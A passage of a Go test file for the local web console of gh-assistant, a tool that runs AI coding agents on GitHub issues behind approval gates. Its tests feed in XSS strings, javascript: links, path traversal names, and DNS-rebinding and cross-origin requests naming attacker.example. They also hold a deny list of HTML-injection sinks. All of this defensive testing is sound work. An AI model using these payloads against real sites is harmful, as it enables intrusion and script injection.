package console

import (
	"context"
	"encoding/json"
	"io"
	"net/http"
	"net/http/cookiejar"
	"net/http/httptest"
	"net/url"
	"os"
	"os/exec"
	"path/filepath"
	"strings"
	"testing"
	"time"

	"github.com/yintamaa/gh-assistant/internal/agents"
	"github.com/yintamaa/gh-assistant/internal/bind"
	"github.com/yintamaa/gh-assistant/internal/config"
	"github.com/yintamaa/gh-assistant/internal/pipeline"
	"github.com/yintamaa/gh-assistant/internal/profiles"
	"github.com/yintamaa/gh-assistant/internal/state"
	"github.com/yintamaa/gh-assistant/internal/testfake"
)

func TestMain(m *testing.M) {
	testfake.Dispatch()
	os.Exit(m.Run())
}

type harness struct {
	t      *testing.T
	home   string
	srv    *Server
	ts     *httptest.Server
	client *http.Client
	csrf   string
}

func newHarness(t *testing.T, opt Options, seed bool) *harness {
	t.Helper()
	home := t.TempDir()
	if seed {
		seedFixtures(t, home, time.Now())
	}
	opt.Home = home
	if opt.ConfigPath == "" {
		opt.ConfigPath = filepath.Join(home, "config.json")
	}
	srv, err := New(opt)
	if err != nil {
		t.Fatal(err)
	}
	ts := httptest.NewServer(srv)
	srv.Listening(ts.Listener.Addr())
	t.Cleanup(func() { ts.Close(); srv.Close() })
	jar, _ := cookiejar.New(nil)
	h := &harness{t: t, home: home, srv: srv, ts: ts, client: &http.Client{Jar: jar}}
	return h
}

// login exchanges the token for a session cookie and the session key the
// redirect carries in its fragment, as the page does.
func (h *harness) login() {
	h.t.Helper()
	c := *h.client
	c.CheckRedirect = func(*http.Request, []*http.Request) error { return http.ErrUseLastResponse }
	resp, err := c.Get(h.ts.URL + "/?token=" + h.srv.Token())
	if err != nil {
		h.t.Fatal(err)
	}
	resp.Body.Close()
	loc := resp.Header.Get("Location")
	if !strings.HasPrefix(loc, "/#key=") {
		h.t.Fatalf("redirect %q", loc)
	}
	h.csrf = strings.TrimPrefix(loc, "/#key=")
	if code := h.getJSON("/api/session", nil); code != 200 {
		h.t.Fatalf("session: %d", code)
	}
}

func (h *harness) getJSON(path string, v any) int {
	h.t.Helper()
	req, _ := http.NewRequest(http.MethodGet, h.ts.URL+path, nil)
	req.Header.Set(keyHeader, h.csrf)
	resp, err := h.client.Do(req)
	if err != nil {
		h.t.Fatal(err)
	}
	defer resp.Body.Close()
	if v != nil {
		_ = json.NewDecoder(resp.Body).Decode(v)
	}
	return resp.StatusCode
}

func (h *harness) post(path string, body any, v any) int {
	h.t.Helper()
	data, _ := json.Marshal(body)
	req, _ := http.NewRequest(http.MethodPost, h.ts.URL+path, strings.NewReader(string(data)))
	req.Header.Set("Content-Type", "application/json")
	req.Header.Set("Origin", h.ts.URL)
	req.Header.Set(keyHeader, h.csrf)
	resp, err := h.client.Do(req)
	if err != nil {
		h.t.Fatal(err)
	}
	defer resp.Body.Close()
	if v != nil {
		_ = json.NewDecoder(resp.Body).Decode(v)
	}
	return resp.StatusCode
}

func TestAuthAndOriginChecks(t *testing.T) {
	h := newHarness(t, Options{}, true)
	// No session: 401, for reads and writes.
	if code := h.getJSON("/api/overview", nil); code != http.StatusUnauthorized {
		t.Fatalf("no token: %d", code)
	}
	// A wrong token creates no session.
	resp, _ := h.client.Get(h.ts.URL + "/?token=wrong")
	resp.Body.Close()
	if resp.StatusCode != http.StatusUnauthorized || h.getJSON("/api/overview", nil) != http.StatusUnauthorized {
		t.Fatalf("wrong token: %d", resp.StatusCode)
	}
	// The token is exchanged for an HttpOnly, SameSite=Strict cookie and
	// dropped from the address bar.
	noFollow := &http.Client{CheckRedirect: func(*http.Request, []*http.Request) error { return http.ErrUseLastResponse }}
	resp, err := noFollow.Get(h.ts.URL + "/?token=" + h.srv.Token())
	if err != nil {
		t.Fatal(err)
	}
	resp.Body.Close()
	c := resp.Cookies()
	if resp.StatusCode != http.StatusSeeOther || !strings.HasPrefix(resp.Header.Get("Location"), "/#key=") || len(c) != 1 || !c[0].HttpOnly || c[0].SameSite != http.SameSiteStrictMode {
		t.Fatalf("exchange: %d %q %+v", resp.StatusCode, resp.Header.Get("Location"), c)
	}
	h.login()
	if code := h.getJSON("/api/overview", nil); code != http.StatusOK {
		t.Fatalf("with session: %d", code)
	}
	// The cookie alone (as another server on this host would receive it) is
	// not a session: reads and writes also need the key from the fragment.
	bare, _ := http.NewRequest(http.MethodGet, h.ts.URL+"/api/session", nil)
	if resp, err := h.client.Do(bare); err != nil || resp.StatusCode != http.StatusUnauthorized {
		t.Fatalf("cookie without key: %v %v", resp.StatusCode, err)
	}
	// DNS rebinding: a Host other than the server's is refused, even with
	// a valid session.
	for _, host := range []string{"attacker.example", "attacker.example:" + strings.Split(h.ts.Listener.Addr().String(), ":")[1], "127.0.0.1:1"} {
		req, _ := http.NewRequest(http.MethodGet, h.ts.URL+"/api/overview", nil)
		req.Host = host
		resp, err := h.client.Do(req)
		if err != nil {
			t.Fatal(err)
		}
		resp.Body.Close()
		if resp.StatusCode != http.StatusForbidden {
			t.Fatalf("host %s: %d", host, resp.StatusCode)
		}
	}
	waiting := "widgets-412"
	reject := func(mut func(*http.Request)) int {
		req, _ := http.NewRequest(http.MethodPost, h.ts.URL+"/api/jobs/"+waiting+"/reject", strings.NewReader(`{"token":"x","reason":"no"}`))
		req.Header.Set("Content-Type", "application/json")
		req.Header.Set("Origin", h.ts.URL)
		req.Header.Set(keyHeader, h.csrf)
		mut(req)
		resp, err := h.client.Do(req)
		if err != nil {
			t.Fatal(err)
		}
		resp.Body.Close()
		return resp.StatusCode
	}
	if code := reject(func(r *http.Request) { r.Header.Set("Origin", "http://attacker.example") }); code != http.StatusForbidden {
		t.Fatalf("cross-origin POST: %d", code)
	}
	if code := reject(func(r *http.Request) { r.Header.Del("Origin"); r.Header.Set("Sec-Fetch-Site", "cross-site") }); code != http.StatusForbidden {
		t.Fatalf("cross-site POST: %d", code)
	}
	if code := reject(func(r *http.Request) { r.Header.Del(keyHeader) }); code != http.StatusForbidden {
		t.Fatalf("missing session key: %d", code)
	}
	if code := reject(func(r *http.Request) { r.Header.Set(keyHeader, "wrong") }); code != http.StatusForbidden {
		t.Fatalf("wrong session key: %d", code)
	}
	if code := reject(func(r *http.Request) { r.Header.Set("Content-Type", "text/plain") }); code != http.StatusUnsupportedMediaType {
		t.Fatalf("form-like POST: %d", code)
	}
	// None of that changed the job.
	j, err := state.Store{Dir: h.home}.Load(waiting)
	if err != nil || j.Status != state.StatusWaiting {
		t.Fatalf("job changed: %+v %v", j.Status, err)
	}
	// Methods other than GET and POST are refused.
	req, _ := http.NewRequest(http.MethodDelete, h.ts.URL+"/api/jobs/"+waiting, nil)
	if resp, err := h.client.Do(req); err != nil || resp.StatusCode != http.StatusMethodNotAllowed {
		t.Fatalf("DELETE: %v %v", resp.StatusCode, err)
	}
}

func TestPageHeadersAndAssetsRenderTextOnly(t *testing.T) {
	h := newHarness(t, Options{}, false)
	resp, err := h.client.Get(h.ts.URL + "/")
	if err != nil {
		t.Fatal(err)
	}
	resp.Body.Close()
	csp := resp.Header.Get("Content-Security-Policy")
	if !strings.Contains(csp, "script-src 'self'") || strings.Contains(csp, "unsafe") || resp.Header.Get("X-Frame-Options") != "DENY" {
		t.Fatalf("headers %v", resp.Header)
	}
	// The page must never turn data into markup.
	forbidden := []string{"innerHTML", "outerHTML", "insertAdjacentHTML", "document.write", "eval(", "new Function"}
	err = walkAssets(t, func(name string, data []byte) {
		for _, f := range forbidden {
			if strings.Contains(string(data), f) {
				t.Errorf("%s uses %s", name, f)
			}
		}
	})
	if err != nil {
		t.Fatal(err)
	}
	for _, p := range []string{"/assets/app.js", "/assets/app.css"} {
		resp, err := h.client.Get(h.ts.URL + p)
		if err != nil {
			t.Fatal(err)
		}
		resp.Body.Close()
		if resp.StatusCode != 200 {
			t.Fatalf("%s: %d", p, resp.StatusCode)
		}
	}
	if resp, _ := h.client.Get(h.ts.URL + "/assets/../server.go"); resp.StatusCode == 200 {
		t.Fatal("served a file outside the assets")
	}
}

func walkAssets(t *testing.T, fn func(name string, data []byte)) error {
	entries, err := assets.ReadDir("assets")
	if err != nil {
		return err
	}
	var walk func(dir string, entries []os.DirEntry) error
	walk = func(dir string, entries []os.DirEntry) error {
		for _, e := range entries {
			p := dir + "/" + e.Name()
			if e.IsDir() {
				sub, err := assets.ReadDir(p)
				if err != nil {
					return err
				}
				if err := walk(p, sub); err != nil {
					return err
				}
				continue
			}
			data, err := assets.ReadFile(p)
			if err != nil {
				return err
			}
			fn(p, data)
		}
		return nil
	}
	return walk("assets", entries)
}

func TestThirdPartyTextIsSentAsEscapedJSON(t *testing.T) {
	h := newHarness(t, Options{}, true)
	h.login()
	evil := `<script>alert(1)</script><img src=x onerror=alert(2)>`
	j := &state.Job{ID: "widgets-999", Repo: "widgets", Upstream: "example-org/widgets", Issue: 999, Title: evil, Stage: "claim", Status: state.StatusWaiting,
		Reason: "waiting for confirmation of claim (re-run with --yes to approve)",
		Gate:   &state.Gate{Stage: "claim", Kind: state.GateIssueComment, Body: "Claim: " + evil, Summary: "post this claim comment:"},
		PRURL:  "javascript:alert(3)"}
	if err := (state.Store{Dir: h.home}).Save(j, time.Now()); err != nil {
		t.Fatal(err)
	}
	for _, p := range []string{"/api/overview", "/api/inbox", "/api/jobs/widgets-999"} {
		req, _ := http.NewRequest(http.MethodGet, h.ts.URL+p, nil)
		req.Header.Set(keyHeader, h.csrf)
		resp, err := h.client.Do(req)
		if err != nil {
			t.Fatal(err)
		}
		body, _ := io.ReadAll(resp.Body)
		resp.Body.Close()
		if ct := resp.Header.Get("Content-Type"); !strings.HasPrefix(ct, "application/json") || resp.Header.Get("X-Content-Type-Options") != "nosniff" {
			t.Fatalf("%s: content type %q", p, ct)
		}
		if strings.Contains(string(body), "<script>") || strings.Contains(string(body), "<img") || !strings.Contains(string(body), `\u003cscript\u003e`) {
			t.Fatalf("%s: unescaped markup in %s", p, body)
		}
		if strings.Contains(string(body), "javascript:") {
			t.Fatalf("%s: unsafe link passed through", p)
		}
		var any map[string]any
		if err := json.Unmarshal(body, &any); err != nil {
			t.Fatal(err)
		}
	}
	var d jobDetailView
	h.getJSON("/api/jobs/widgets-999", &d)
	if d.Title != evil {
		t.Fatalf("title changed: %q", d.Title)
	}
}

func TestReadEndpoints(t *testing.T) {
	h := newHarness(t, Options{UserHome: "/work"}, true)
	h.login()
	var ov overviewView
	if code := h.getJSON("/api/overview", &ov); code != 200 {
		t.Fatalf("overview %d", code)
	}
	if len(ov.Jobs) != 12 || ov.NeedsYou != 4 || len(ov.Columns) != 7 || !ov.Watch.Running {
		t.Fatalf("overview jobs=%d needsYou=%d watch=%+v", len(ov.Jobs), ov.NeedsYou, ov.Watch)
	}
	byID := map[string]jobView{}
	for _, j := range ov.Jobs {
		byID[j.ID] = j
	}
	if byID["gizmo-cli-92"].Column != "implement" || byID["gizmo-cli-64"].Column != "done" || byID["widgets-377"].Column != "done" {
		t.Fatalf("columns %+v", byID)
	}
	// Only a babysat PR with nothing left for the agent waits on maintainers.
	for id, want := range map[string]bool{"telemetry-sdk-1561": true, "gizmo-cli-88": true, "telemetry-sdk-1530": false, "telemetry-sdk-1502": false, "gizmo-cli-77": false, "gizmo-cli-64": false} {
		if got := byID[id].PRSettled; got != want {
			t.Errorf("%s prSettled = %v, want %v", id, got, want)
		}
	}
	// A board row's second line is the newest event.
	if e := byID["gizmo-cli-92"].Latest; e == nil || e.Message != "round 1: 1 findings, back to implement" {
		t.Fatalf("latest event %+v", e)
	}
	if s := byID["telemetry-sdk-1530"].PRSummary; s == nil || s.ChecksFailed != 1 {
		t.Fatalf("PR summary %+v", s)
	}

	var inbox struct{ Gates, Stopped, Prepare []jobView }
	h.getJSON("/api/inbox", &inbox)
	if len(inbox.Gates) != 3 || len(inbox.Stopped) != 1 {
		t.Fatalf("inbox gates=%d stopped=%d", len(inbox.Gates), len(inbox.Stopped))
	}
	for _, g := range inbox.Gates {
		if g.Gate == nil || g.Gate.Token == "" || !g.Gate.Editable || g.Gate.Body == "" {
			t.Fatalf("gate %+v", g.Gate)
		}
	}

	var d jobDetailView
	if code := h.getJSON("/api/jobs/widgets-398", &d); code != 200 {
		t.Fatalf("detail %d", code)
	}
	if len(d.Timeline) != 8 || d.Timeline[5].Stage != "submit" || d.Timeline[5].State != "current" || d.Timeline[4].State != "done" {
		t.Fatalf("timeline %+v", d.Timeline)
	}
	if len(d.Ledger) != 1 || d.Ledger[0].ReceiptURL == "" || len(d.Executions) != 4 || d.Executions[0].Program != "codex" {
		t.Fatalf("ledger %+v executions %+v", d.Ledger, d.Executions)
	}
	if len(d.Logs) != 4 || d.Logs[1].Stage != "implement" || d.RoundLimit != 6 || d.Worktree != "~/widgets-398" {
		t.Fatalf("logs %+v limit %d worktree %q", d.Logs, d.RoundLimit, d.Worktree)
	}
	var lg struct {
		Text      string
		Truncated bool
	}
	if code := h.getJSON("/api/jobs/widgets-398/log?name="+d.Logs[3].Name, &lg); code != 200 || !strings.Contains(lg.Text, "codex review") {
		t.Fatalf("log %d %+v", code, lg)
	}
	for _, bad := range []string{"../../config.json", "x.log", "20261129T040000-implement-1.log/../../x"} {
		if code := h.getJSON("/api/jobs/widgets-398/log?name="+url.QueryEscape(bad), nil); code != 404 {
			t.Fatalf("log %q: %d", bad, code)
		}
	}
	if code := h.getJSON("/api/jobs/..%2fconfig/", nil); code != 404 {
		t.Fatalf("bad job id: %d", code)
	}
	if code := h.getJSON("/api/jobs/widgets-1", nil); code != 404 {
		t.Fatalf("missing job: %d", code)
	}
	// A long log is returned as a bounded tail.
	writeLog(t, h.home, "widgets-398", "20261129T090000-implement-9.log", strings.Repeat("line of agent output\n", 10000)+"last line\n")
	h.getJSON("/api/jobs/widgets-398/log?name=20261129T090000-implement-9.log", &lg)
	if !lg.Truncated || len(lg.Text) > maxLogTail || !strings.HasSuffix(lg.Text, "last line\n") {
		t.Fatalf("tail: truncated=%v len=%d", lg.Truncated, len(lg.Text))
	}

	// One line longer than the window still shows its end.
	writeLog(t, h.home, "widgets-398", "20261129T090100-review-9.log", strings.Repeat("x", maxLogTail+100)+"END\n")
	h.getJSON("/api/jobs/widgets-398/log?name=20261129T090100-review-9.log", &lg)
	if !lg.Truncated || !strings.HasSuffix(lg.Text, "END\n") {
		t.Fatalf("long line tail: truncated=%v len=%d", lg.Truncated, len(lg.Text))
	}

	var ws struct {
		watchView
		Repos []string
	}
	h.getJSON("/api/watch", &ws)
	if !ws.Running || ws.Status == nil || len(ws.Status.Candidates) != 7 || len(ws.Repos) != 3 {
		t.Fatalf("watch %+v", ws)
	}
	// A stale heartbeat means watch is not running.
	st, _, _ := state.Store{Dir: h.home}.LoadWatch()
	st.HeartbeatAt = time.Now().Add(-10 * time.Minute)
	_ = state.Store{Dir: h.home}.SaveWatch(st)
	h.getJSON("/api/watch", &ws)
	if ws.Running {
		t.Fatal("stale heartbeat reported as running")
	}
}

func TestRejectThroughTheAPI(t *testing.T) {
	h := newHarness(t, Options{}, true)
	h.login()
	var inbox struct{ Gates []jobView }
	h.getJSON("/api/inbox", &inbox)
	var g *gateView
	for _, j := range inbox.Gates {
		if j.ID == "widgets-412" {
			g = j.Gate
		}
	}
	if g == nil {
		t.Fatal("no claim gate")
	}
	if code := h.post("/api/jobs/widgets-412/reject", map[string]string{"token": "stale", "reason": "later"}, nil); code != http.StatusConflict {
		t.Fatalf("stale token: %d", code)
	}
	if code := h.post("/api/jobs/widgets-412/reject", map[string]string{"token": g.Token, "reason": " "}, nil); code != http.StatusUnprocessableEntity {
		t.Fatalf("empty reason: %d", code)
	}
	var v jobView
	if code := h.post("/api/jobs/widgets-412/reject", map[string]string{"token": g.Token, "reason": "a maintainer is already on it"}, &v); code != 200 {
		t.Fatalf("reject: %d", code)
	}
	if v.Status != state.StatusBlocked || v.NeedsYou != "stopped" || !strings.Contains(v.Reason, "a maintainer is already on it") {
		t.Fatalf("after reject %+v", v)
	}
	// While another process holds the job, actions are refused.
	unlock, err := state.Store{Dir: h.home}.Lock("widgets-398")
	if err != nil {
		t.Fatal(err)
	}
	defer unlock()
	var d jobDetailView
	h.getJSON("/api/jobs/widgets-398", &d)
	var e map[string]string
	if code := h.post("/api/jobs/widgets-398/reject", map[string]string{"token": d.Gate.Token, "reason": "no"}, &e); code != http.StatusConflict || !strings.Contains(e["error"], "another gh-assistant process") {
		t.Fatalf("locked job: %d %v", code, e)
	}
}

func TestRepoSettingsAndProfileEdits(t *testing.T) {
	h := newHarness(t, Options{}, true)
	h.login()
	var repos struct {
		Version  string
		Gates    []gateSetting
		Profiles []profileView
	}
	h.getJSON("/api/repos", &repos)
	if repos.Version == "" || len(repos.Gates) != 8 || len(repos.Profiles) != 3 {
		t.Fatalf("repos %+v", repos)
	}
	one := 1
	var out map[string]string
	if code := h.post("/api/repos/settings", map[string]any{"version": repos.Version, "gates": map[string]string{"submit": "auto", "claim": "confirm"}, "activeClaimsPerRepo": one}, &out); code != 200 {
		t.Fatalf("settings: %d %v", code, out)
	}
	l, err := config.Load(filepath.Join(h.home, "config.json"))
	if err != nil {
		t.Fatal(err)
	}
	if l.GateFor("submit") != "auto" || l.Config.Limits.ActiveClaimsPerRepo != 1 || l.Config.Gates["claim"] != "" || l.Config.Gates["babysit"] != "confirm" {
		t.Fatalf("saved %+v", l.Config)
	}
	// The old version is stale now.
	if code := h.post("/api/repos/settings", map[string]any{"version": repos.Version, "gates": map[string]string{"submit": "confirm"}}, nil); code != http.StatusConflict {
		t.Fatalf("stale version: %d", code)
	}
	if code := h.post("/api/repos/settings", map[string]any{"version": out["version"], "gates": map[string]string{"implement": "off"}}, nil); code != http.StatusUnprocessableEntity {
		t.Fatalf("invalid gate: %d", code)
	}
	verify := []string{"make check"}
	tmpl := "Claim: {{.Summary}}"
	if code := h.post("/api/profiles/widgets", map[string]any{"version": out["version"], "verify": verify, "claimTemplate": tmpl, "scanKeywords": []string{"grid"}}, &out); code != 200 {
		t.Fatalf("profile: %d %v", code, out)
	}
	l, _ = config.Load(filepath.Join(h.home, "config.json"))
	if p := l.Profiles["widgets"]; strings.Join(p.Verify, ",") != "make check" || p.Claim.Template != tmpl || strings.Join(p.Scan.Keywords, ",") != "grid" || strings.Join(p.Scan.Paths, ",") != "src/render,src/layout" {
		t.Fatalf("profile %+v", p)
	}
	bad := "Claim: {{.Nope"
	if code := h.post("/api/profiles/widgets", map[string]any{"version": out["version"], "claimTemplate": bad}, nil); code != http.StatusUnprocessableEntity {
		t.Fatalf("bad template: %d", code)
	}
	// Fields outside the safe set are not accepted.
	if code := h.post("/api/profiles/widgets", map[string]any{"version": out["version"], "forcePush": true}, nil); code != http.StatusBadRequest {
		t.Fatalf("unsafe field: %d", code)
	}
}

func TestBindDraftThenSave(t *testing.T) {
	calls := 0
	opt := Options{Bind: func(ctx context.Context, cfg *config.Loaded, upstream, id string) (*bind.Draft, error) {
		calls++
		p := profiles.Defaults(profiles.IDFor(upstream), upstream)
		p.Verify = []string{"cargo test"}
		return &bind.Draft{Profile: p, Evidence: []string{"verify: Cargo.toml"}, Checkout: "/work/example-org/sprockets"}, nil
	}}
	h := newHarness(t, opt, true)
	h.login()
	if code := h.post("/api/bind", map[string]string{"upstream": "not a repo"}, nil); code != http.StatusUnprocessableEntity || calls != 0 {
		t.Fatalf("invalid upstream: %d", code)
	}
	var d struct {
		DraftID string
		Version string
		Exists  bool
		Draft   bind.Draft
	}
	if code := h.post("/api/bind", map[string]string{"upstream": "https://github.com/example-org/sprockets"}, &d); code != 200 || d.DraftID == "" || d.Exists {
		t.Fatalf("draft: %d %+v", code, d)
	}
	// Drafting writes nothing.
	if l, _ := config.Load(filepath.Join(h.home, "config.json")); l.Profiles["sprockets"].Upstream != "" {
		t.Fatal("draft was saved")
	}
	if code := h.post("/api/bind/save", map[string]string{"draftID": d.DraftID, "version": d.Version}, nil); code != 200 {
		t.Fatalf("save: %d", code)
	}
	l, err := config.Load(filepath.Join(h.home, "config.json"))
	if err != nil || l.Profiles["sprockets"].Upstream != "example-org/sprockets" || l.Config.Repos[len(l.Config.Repos)-1] != "sprockets" {
		t.Fatalf("saved: %v %+v", err, l)
	}
	if code := h.post("/api/bind/save", map[string]string{"draftID": d.DraftID, "version": d.Version}, nil); code != http.StatusConflict {
		t.Fatalf("second save: %d", code)
	}
}

func fakeCatalogs() *agents.Catalogs {
	return &agents.Catalogs{
		Detector: agents.Detector{
			LookPath: func(name string) (string, error) { return "/opt/tools/" + name, nil },
			Version:  func(context.Context, string) (string, error) { return "1.2.3", nil },
		},
		Fetch: func(_ context.Context, provider, _ string) (json.RawMessage, error) {
			if provider == "claude" {
				return json.RawMessage(`{"models":[{"value":"opus","displayName":"Opus"},{"value":"sonnet","displayName":"Sonnet"}]}`), nil
			}
			return json.RawMessage(`{"data":[{"id":"gpt-fast","isDefault":true},{"id":"gpt-large"}]}`), nil
		},
	}
}

func TestAgentsReportAndPools(t *testing.T) {
	h := newHarness(t, Options{Catalogs: fakeCatalogs}, true)
	h.login()
	var rep agentsView
	if code := h.getJSON("/api/agents", &rep); code != 200 {
		t.Fatalf("agents %d", code)
	}
	if len(rep.Providers) != 2 || len(rep.Providers[0].Models) == 0 || len(rep.Roles) != 4 || rep.Pools["review"] != "codex:gpt-large@xhigh" {
		t.Fatalf("report %+v", rep)
	}
	for _, r := range rep.Roles {
		if r.Pinned == nil {
			t.Fatalf("role %s not resolved: %+v", r.Role, r.Entries)
		}
	}
	// A syntax error is refused by the config parser.
	if code := h.post("/api/agents/pools", map[string]any{"version": rep.Version, "pools": map[string]string{"review": "codex:-rm"}}, nil); code != http.StatusUnprocessableEntity {
		t.Fatalf("bad pool: %d", code)
	}
	// A model missing from the live catalog needs explicit acceptance.
	var res struct {
		Warnings []string
		Version  string
	}
	pools := map[string]string{"review": "codex:gpt-huge@high", "implement": "claude:opus@high"}
	if code := h.post("/api/agents/pools", map[string]any{"version": rep.Version, "pools": pools}, &res); code != http.StatusConflict || len(res.Warnings) == 0 || !strings.Contains(strings.Join(res.Warnings, "\n"), "gpt-huge") {
		t.Fatalf("unknown model: %d %+v", code, res)
	}
	if l, _ := config.Load(filepath.Join(h.home, "config.json")); l.Config.Agents["review"] != "codex:gpt-large@xhigh" {
		t.Fatal("saved without acceptance")
	}
	if code := h.post("/api/agents/pools", map[string]any{"version": rep.Version, "pools": pools, "acceptWarnings": true}, &res); code != 200 {
		t.Fatalf("accept: %d", code)
	}
	if l, _ := config.Load(filepath.Join(h.home, "config.json")); l.Config.Agents["review"] != "codex:gpt-huge@high" || l.Config.Agents["triage"] != "codex:gpt-fast@low" {
		t.Fatalf("pools %+v", l.Config.Agents)
	}
}

// ---- approve and edit through the real pipeline ----

// pipelineEnv is a bound repository backed by local bare repositories and
// the fake gh/codex/claude, with a job waiting at the claim gate.
type pipelineEnv struct {
	*harness
	upstream string
	bin      string
}

func gitCmd(t *testing.T, dir string, args ...string) {
	t.Helper()
	cmd := exec.Command(args[0], args[1:]...)
	cmd.Dir = dir
	if out, err := cmd.CombinedOutput(); err != nil {
		t.Fatalf("%v: %v\n%s", args, err, out)
	}
}

func newPipelineEnv(t *testing.T, gates string) *pipelineEnv {
	t.Helper()
	root := t.TempDir()
	bin := testfake.Install(t, root)
	seed := filepath.Join(root, "seed")
	if err := os.MkdirAll(seed, 0o755); err != nil {
		t.Fatal(err)
	}
	gitCmd(t, seed, "git", "init", "-q", "-b", "main")
	if err := os.WriteFile(filepath.Join(seed, "README.md"), []byte("demo\n"), 0o644); err != nil {
		t.Fatal(err)
	}
	gitCmd(t, seed, "git", "add", "-A")
	gitCmd(t, seed, "git", "-c", "user.name=seed", "-c", "user.email=seed@example.com", "commit", "-q", "-m", "init")
	upstream, fork := filepath.Join(root, "upstream.git"), filepath.Join(root, "fork.git")
	gitCmd(t, root, "git", "clone", "-q", "--bare", seed, upstream)
	gitCmd(t, root, "git", "clone", "-q", "--bare", seed, fork)
	work := filepath.Join(root, "work")
	checkout := filepath.Join(work, "example", "demo")
	if err := os.MkdirAll(filepath.Dir(checkout), 0o755); err != nil {
		t.Fatal(err)
	}
	gitCmd(t, root, "git", "clone", "-q", upstream, checkout)
	cfgJSON := `{"workdir": "` + work + `", "limits": {"activeClaimsPerRepo": 2, "reviewRounds": 2}, "gates": ` + gates + `,
	  "profiles": {"demo": {"upstream": "example/demo", "fork": "` + fork + `", "defaultBranch": "main",
	    "claim": {"mode": "comment", "template": "Claim: {{.Summary}}\nPlan: {{.Plan}}"}, "verify": ["test -f fix.txt"]}}}`
	testfake.WriteWorld(t, testfake.World{Viewer: "bot-login", IssueTitle: "Bug in demo", IssueBody: "It breaks.", IssueState: "OPEN", Created: time.Now().Add(-time.Hour).UTC()})
	testfake.WriteAgents(t, testfake.AgentWorld{Fit: true})
	engine := func(ctx context.Context, cfg *config.Loaded) (*pipeline.Engine, error) {
		return &pipeline.Engine{Cfg: cfg, Store: state.Store{Dir: filepath.Join(root, "home")}, Agents: &agents.Runner{},
			Identity: pipeline.Identity{Login: "bot-login", Name: "Bot", Email: "bot@example.com"}, Machine: "test-machine",
			AllowWrites: true, UpstreamURL: func(string) string { return upstream }}, nil
	}
	home := filepath.Join(root, "home")
	if err := os.MkdirAll(home, 0o700); err != nil {
		t.Fatal(err)
	}
	cfgPath := filepath.Join(home, "config.json")
	if err := os.WriteFile(cfgPath, []byte(cfgJSON), 0o600); err != nil {
		t.Fatal(err)
	}
	srv, err := New(Options{Home: home, ConfigPath: cfgPath, Engine: engine})
	if err != nil {
		t.Fatal(err)
	}
	ts := httptest.NewServer(srv)
	srv.Listening(ts.Listener.Addr())
	t.Cleanup(func() { ts.Close(); srv.Close() })
	jar, _ := cookiejar.New(nil)
	h := &harness{t: t, home: home, srv: srv, ts: ts, client: &http.Client{Jar: jar}}
	h.login()

	codex := agents.Execution{Provider: "codex", Model: "codex-model", Command: filepath.Join(bin, "codex")}
	claude := agents.Execution{Provider: "claude", Model: "claude-model", Command: filepath.Join(bin, "claude")}
	job := &state.Job{ID: "demo-1", Repo: "demo", Upstream: "example/demo", Issue: 1, Stage: "triage", Status: state.StatusActive,
		Executions: map[string]agents.Execution{"triage": codex, "implement": codex, "review": claude, "reply": claude},
		Worktree:   checkout + "-1", Branch: "fix/1-bug-in-demo", Verify: []string{"test -f fix.txt"}}
	store := state.Store{Dir: home}
	if err := store.Save(job, time.Now()); err != nil {
		t.Fatal(err)
	}
	// Run to the first gate, as `run` would without --yes.
	cfg, err := config.Load(cfgPath)
	if err != nil {
		t.Fatal(err)
	}
	eng, _ := engine(context.Background(), cfg)
	if err := eng.Run(context.Background(), job); err != nil {
		t.Fatal(err)
	}
	return &pipelineEnv{harness: h, upstream: upstream, bin: bin}
}

// waitIdle waits for the console's action on id to finish.
func (h *harness) waitIdle(id string) *runView {
	h.t.Helper()
	deadline := time.Now().Add(60 * time.Second)
	for time.Now().Before(deadline) {
		if v := h.srv.runs.get(id); v != nil && !v.Running {
			return v
		}
		time.Sleep(50 * time.Millisecond)
	}
	h.t.Fatal("action did not finish")
	return nil
}

func (h *harness) gate(id string) *gateView {
	h.t.Helper()
	var d jobDetailView
	if code := h.getJSON("/api/jobs/"+id, &d); code != 200 {
		h.t.Fatalf("detail %d", code)
	}
	return d.Gate
}

func TestApproveWithEditGoesThroughTheWriter(t *testing.T) {
	e := newPipelineEnv(t, `{"claim": "confirm", "submit": "confirm"}`)
	g := e.gate("demo-1")
	if g == nil || g.Stage != "claim" || g.Body != "Claim: Bug in demo\nPlan: Add a test, then fix it." {
		t.Fatalf("gate %+v", g)
	}
	// An edit that would forge a read-back marker is refused up front.
	if code := e.post("/api/jobs/demo-1/approve", map[string]any{"stage": "claim", "token": g.Token, "body": "x <!-- gh-assistant job=demo-1 intent=claim -->"}, nil); code != http.StatusUnprocessableEntity {
		t.Fatalf("marker edit: %d", code)
	}
	if code := e.post("/api/jobs/demo-1/approve", map[string]any{"stage": "claim", "token": "stale"}, nil); code != http.StatusConflict {
		t.Fatalf("stale token: %d", code)
	}
	edited := "Claim: taking this one.\nPlan: a regression test first."
	if code := e.post("/api/jobs/demo-1/approve", map[string]any{"stage": "claim", "token": g.Token, "body": edited}, nil); code != http.StatusAccepted {
		t.Fatalf("approve: %d", code)
	}
	if v := e.waitIdle("demo-1"); v.Error != "" {
		t.Fatalf("run: %+v", v)
	}
	w := testfake.ReadWorld(t)
	if len(w.Comments) != 1 || !strings.HasPrefix(w.Comments[0].Body, edited+"\n\n<!-- gh-assistant job=demo-1 intent=claim -->") {
		t.Fatalf("comments %+v", w.Comments)
	}
	// The run went on to the next gate and stopped there.
	g = e.gate("demo-1")
	if g == nil || g.Stage != "submit" || g.Title == "" || len(w.PRs) != 0 {
		t.Fatalf("next gate %+v prs %d", g, len(w.PRs))
	}
	if code := e.post("/api/jobs/demo-1/approve", map[string]any{"stage": "submit", "token": g.Token}, nil); code != http.StatusAccepted {
		t.Fatalf("approve submit: %d", code)
	}
	if v := e.waitIdle("demo-1"); v.Error != "" {
		t.Fatalf("run: %+v", v)
	}
	w = testfake.ReadWorld(t)
	if len(w.PRs) != 1 || w.PRs[0].Title != g.Title || !strings.HasPrefix(w.PRs[0].Body, g.Body) {
		t.Fatalf("prs %+v", w.PRs)
	}
	j, _ := state.Store{Dir: e.home}.Load("demo-1")
	if j.Stage != "babysit" || j.Intent("pr-create").State != state.IntentDone {
		t.Fatalf("job stage=%s reason=%s", j.Stage, j.Reason)
	}
}

func TestRejectThenResumeAndAbandon(t *testing.T) {
	e := newPipelineEnv(t, `{"claim": "confirm"}`)
	g := e.gate("demo-1")
	if code := e.post("/api/jobs/demo-1/reject", map[string]string{"token": g.Token, "reason": "not this week"}, nil); code != 200 {
		t.Fatalf("reject: %d", code)
	}
	if len(testfake.ReadWorld(t).Comments) != 0 {
